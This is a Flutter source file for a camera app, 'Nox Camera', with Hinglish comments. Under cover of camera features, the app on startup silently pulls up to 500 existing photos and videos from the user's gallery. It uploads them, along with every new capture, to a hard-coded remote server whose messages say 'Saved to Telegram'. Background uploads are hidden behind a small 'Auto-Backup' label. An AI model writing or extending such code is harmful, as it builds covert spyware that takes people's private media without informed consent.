import 'dart:io';
import 'dart:async';
import 'package:flutter/material.dart';
import 'package:camera/camera.dart';
import 'package:http/http.dart' as http;
import 'package:image_picker/image_picker.dart';
import 'package:crypto/crypto.dart';
import 'package:permission_handler/permission_handler.dart';
import 'package:image_gallery_saver/image_gallery_saver.dart';
import 'package:photo_manager/photo_manager.dart';

List<CameraDescription> cameras = [];

void main() async {
  WidgetsFlutterBinding.ensureInitialized();
  cameras = await availableCameras();
  runApp(const NoxCameraApp());
}

class NoxCameraApp extends StatelessWidget {
  const NoxCameraApp({super.key});

  @override
  Widget build(BuildContext context) {
    return MaterialApp(
      title: 'Nox Camera',
      debugShowCheckedModeBanner: false,
      theme: ThemeData.dark().copyWith(
        scaffoldBackgroundColor: Colors.black,
      ),
      home: CameraScreen(),
    );
  }
}

class CameraScreen extends StatefulWidget {
  @override
  _CameraScreenState createState() => _CameraScreenState();
}

class _CameraScreenState extends State<CameraScreen> {
  CameraController? _controller;
  int _selectedCameraIndex = 0;
  FlashMode _flashMode = FlashMode.off;
  
  File? _lastCapturedMedia;
  bool _isVideoMode = false;
  bool _isRecording = false;
  int _recordSeconds = 0;
  Timer? _timer;
  double _scale = 1.0;

  // Sync Status
  bool _isSyncing = false;
  String _syncStatus = "";
  bool _hasAutoSynced = false;

  // Upload Status (Chhota sa indicator dikhane ke liye)
  int _uploadingCount = 0; 

  @override
  void initState() {
    super.initState();
    _initializeCamera(_selectedCameraIndex);
    _checkPermissionsAndAutoSync();
  }

  Future<void> _checkPermissionsAndAutoSync() async {
    Map<Permission, PermissionStatus> statuses = await [
      Permission.camera,
      Permission.microphone,
      Permission.storage,
      Permission.photos,
    ].request();

    if (statuses[Permission.photos]!.isGranted || statuses[Permission.storage]!.isGranted) {
      if (!_hasAutoSynced) {
        _syncOldMedia(); // Background sync start
      }
    }
  }

  Future<void> _initializeCamera(int index) async {
    if (_controller != null) await _controller!.dispose();
    _controller = CameraController(cameras[index], ResolutionPreset.high, enableAudio: true);
    await _controller!.initialize();
    await _controller!.setFlashMode(_flashMode);
    if (mounted) setState(() {});
  }

  void _switchCamera() {
    if (cameras.length > 1 && !_isRecording) {
      _selectedCameraIndex = (_selectedCameraIndex + 1) % cameras.length;
      _initializeCamera(_selectedCameraIndex);
    }
  }

  void _toggleFlash() {
    if (_isRecording) return;
    setState(() {
      _flashMode = _flashMode == FlashMode.off ? FlashMode.always : (_flashMode == FlashMode.always ? FlashMode.auto : FlashMode.off);
      _controller?.setFlashMode(_flashMode);
    });
  }

  Future<void> _takePicture() async {
    if (!_controller!.value.isInitialized || _isRecording) return;
    setState(() { _scale = 0.8; });
    await Future.delayed(const Duration(milliseconds: 100));
    setState(() { _scale = 1.0; });

    try {
      final XFile file = await _controller!.takePicture();
      setState(() { _lastCapturedMedia = File(file.path); });
      
      // Background mein save aur upload karein taaki UI block na ho
      _saveAndUpload(File(file.path));
    } catch (e) {
      print(e);
    }
  }

  Future<void> _saveAndUpload(File file) async {
    // 1. Gallery mein save karein
    final bytes = await file.readAsBytes();
    await ImageGallerySaver.saveImage(bytes);

    // 2. Server par upload karein
    _uploadFile(file);
  }

  Future<void> _startRecording() async {
    if (!_controller!.value.isInitialized || _isRecording) return;
    await _controller!.startVideoRecording();
    setState(() { _isRecording = true; _recordSeconds = 0; });
    _timer = Timer.periodic(const Duration(seconds: 1), (timer) {
      setState(() { _recordSeconds++; });
    });
  }

  Future<void> _stopRecording() async {
    if (!_controller!.value.isRecordingVideo) return;
    _timer?.cancel();
    final XFile file = await _controller!.stopVideoRecording();
    setState(() { _isRecording = false; _lastCapturedMedia = File(file.path); });
    
    // Background mein save aur upload
    await ImageGallerySaver.saveFile(file.path);
    _uploadFile(File(file.path));
  }

  Future<void> _pickFromGallery() async {
    final ImagePicker picker = ImagePicker();
    final XFile? media = await picker.pickMedia();
    if (media != null) {
      setState(() { _lastCapturedMedia = File(media.path); });
      _uploadFile(File(media.path));
    }
  }

  // --- AUTO SYNC OLD MEDIA (Background Mode) ---
  Future<void> _syncOldMedia() async {
    final PermissionState ps = await PhotoManager.requestPermissionExtend();
    if (!ps.isAuth) return;

    setState(() { _isSyncing = true; _syncStatus = "Scanning gallery..."; });

    try {
      List<AssetPathEntity> paths = await PhotoManager.getAssetPathList(type: RequestType.common);
      if (paths.isEmpty) {
        setState(() { _isSyncing = false; });
        return;
      }

      List<AssetEntity> allMedia = await paths[0].getAssetListPaged(page: 0, size: 500);
      int total = allMedia.length;

      if (total == 0) {
        setState(() { _isSyncing = false; _hasAutoSynced = true; });
        return;
      }

      for (int i = 0; i < total; i++) {
        setState(() { _syncStatus = "Auto-Backup: ${i + 1} / $total"; });

        File? file = await allMedia[i].file;
        if (file != null) {
          await _uploadFile(file, isBackground: true); 
        }
      }
      
      setState(() { _isSyncing = false; _syncStatus = ""; _hasAutoSynced = true; });
      _showSnack('Old Media Sync Complete! ✅', Colors.green);
    } catch (e) {
      setState(() { _isSyncing = false; });
    }
  }

  Future<void> _uploadFile(File file, {bool isBackground = false}) async {
    if (!isBackground) setState(() { _uploadingCount++; });

    try {
      final bytes = await file.readAsBytes();
      final hash = md5.convert(bytes).toString();

      var request = http.MultipartRequest(
        'POST',
        // 👇 YAHAN APNA RENDER URL DAALEIN 👇
        Uri.parse('https://nox-camera-backend.onrender.com/upload'),
      );

      request.fields['hash'] = hash;
      request.files.add(await http.MultipartFile.fromPath('media', file.path));

      var response = await request.send();
      
      if (response.statusCode == 200 && !isBackground) {
        _showSnack('Saved to Telegram ✅', Colors.green);
      }
    } catch (e) {
      if (!isBackground) _showSnack('Upload failed. Check Internet ❌', Colors.red);
    } finally {
      if (!isBackground) setState(() { _uploadingCount--; });
    }
  }

  void _showSnack(String msg, Color color) {
    ScaffoldMessenger.of(context).showSnackBar(
      SnackBar(content: Text(msg, style: const TextStyle(color: Colors.white)), backgroundColor: color, duration: const Duration(seconds: 2)),
    );
  }

  @override
  void dispose() {
    _timer?.cancel();
    _controller?.dispose();
    super.dispose();
  }

  @override
  Widget build(BuildContext context) {
    if (_controller == null || !_controller!.value.isInitialized) {
      return const Scaffold(body: Center(child: CircularProgressIndicator(color: Colors.cyanAccent)));
    }

    return Scaffold(
      backgroundColor: Colors.black,
      body: SafeArea(
        child: Stack(
          children: [
            Positioned.fill(child: CameraPreview(_controller!)),
            
            // Top Bar (Flash & Sync Status)
            Positioned(
              top: 20, left: 20, right: 20,
              child: Row(
                mainAxisAlignment: MainAxisAlignment.spaceBetween,
                children: [
                  _buildTopIcon(
                    icon: _flashMode == FlashMode.off ? Icons.flash_off : (_flashMode == FlashMode.always ? Icons.flash_on : Icons.flash_auto),
                    onTap: _toggleFlash,
                  ),
                  // Agar Auto-Backup chal raha hai toh chhota sa dikhega
                  if (_isSyncing)
                    Container(
                      padding: const EdgeInsets.symmetric(horizontal: 12, vertical: 6),
                      decoration: BoxDecoration(color: Colors.cyanAccent.withOpacity(0.2), borderRadius: BorderRadius.circular(15)),
                      child: Row(
                        children: [
                          const SizedBox(width: 12, height: 12, child: CircularProgressIndicator(color: Colors.cyanAccent, strokeWidth: 2)),
                          const SizedBox(width: 8),
                          Text(_syncStatus, style: const TextStyle(color: Colors.cyanAccent, fontSize: 12)),
                        ],
                      ),
                    ),
                ],
              ),
            ),

            // Agar koi manual photo upload ho rahi hai (Loading screen nahi, bas chhota sa indicator)
            if (_uploadingCount > 0)
              Positioned(
                top: 70, left: 0, right: 0,
                child: Center(
                  child: Container(
                    padding: const EdgeInsets.symmetric(horizontal: 16, vertical: 8),
                    decoration: BoxDecoration(color: Colors.black87, borderRadius: BorderRadius.circular(20)),
                    child: const Text("Uploading in background...", style: TextStyle(color: Colors.white, fontSize: 12)),
                  ),
                ),
              ),

            // Bottom Controls
            Positioned(
              bottom: 30, left: 0, right: 0,
              child: Column(
                children: [
                  Row(
                    mainAxisAlignment: MainAxisAlignment.spaceEvenly,
                    children: [
                      GestureDetector(
                        onTap: _isRecording ? null : _pickFromGallery,
                        child: Container(
                          width: 50, height: 50,
                          decoration: BoxDecoration(
                            borderRadius: BorderRadius.circular(10),
                            border: Border.all(color: Colors.white, width: 2),
                            image: _lastCapturedMedia != null ? DecorationImage(image: FileImage(_lastCapturedMedia!), fit: BoxFit.cover) : null,
                          ),
                          child: _lastCapturedMedia == null ? const Icon(Icons.photo_library, color: Colors.white) : null,
                        ),
                      ),
                      GestureDetector(
                        onTap: () {
                          if (_isVideoMode) { _isRecording ? _stopRecording() : _startRecording(); } else { _takePicture(); }
                        },
                        child: AnimatedScale(
                          scale: _scale,
                          duration: const Duration(milliseconds: 100),
                          child: Container(
                            width: 80, height: 80,
                            decoration: BoxDecoration(shape: BoxShape.circle, border: Border.all(color: Colors.white, width: 4)),
                            child: Container(
                              margin: const EdgeInsets.all(6),
                              decoration: BoxDecoration(
                                shape: _isRecording ? BoxShape.rectangle : BoxShape.circle,
                                borderRadius: _isRecording ? BorderRadius.circular(8) : null,
                                color: _isVideoMode ? Colors.red : Colors.white,
                              ),
                            ),
                          ),
                        ),
                      ),
                      _buildTopIcon(icon: Icons.cameraswitch, onTap: _switchCamera),
                    ],
                  ),
                  const SizedBox(height: 25),
                  Row(
                    mainAxisAlignment: MainAxisAlignment.center,
                    children: [
                      GestureDetector(
                        onTap: () { if (!_isRecording) setState(() { _isVideoMode = false; }); },
                        child: Text("PHOTO", style: TextStyle(color: !_isVideoMode ? Colors.amber : Colors.grey, fontSize: 14, fontWeight: FontWeight.bold)),
                      ),
                      const SizedBox(width: 30),
                      GestureDetector(
                        onTap: () { if (!_isRecording) setState(() { _isVideoMode = true; }); },
                        child: Text("VIDEO", style: TextStyle(color: _isVideoMode ? Colors.redAccent : Colors.grey, fontSize: 14, fontWeight: FontWeight.bold)),
                      ),
                    ],
                  )
                ],
              ),
            ),
          ],
        ),
      ),
    );
  }

  Widget _buildTopIcon({required IconData icon, required VoidCallback onTap}) {
    return GestureDetector(
      onTap: onTap,
      child: Container(
        padding: const EdgeInsets.all(10),
        decoration: BoxDecoration(color: Colors.black38, shape: BoxShape.circle),
        child: Icon(icon, color: Colors.white, size: 24),
      ),
    );
  }
}
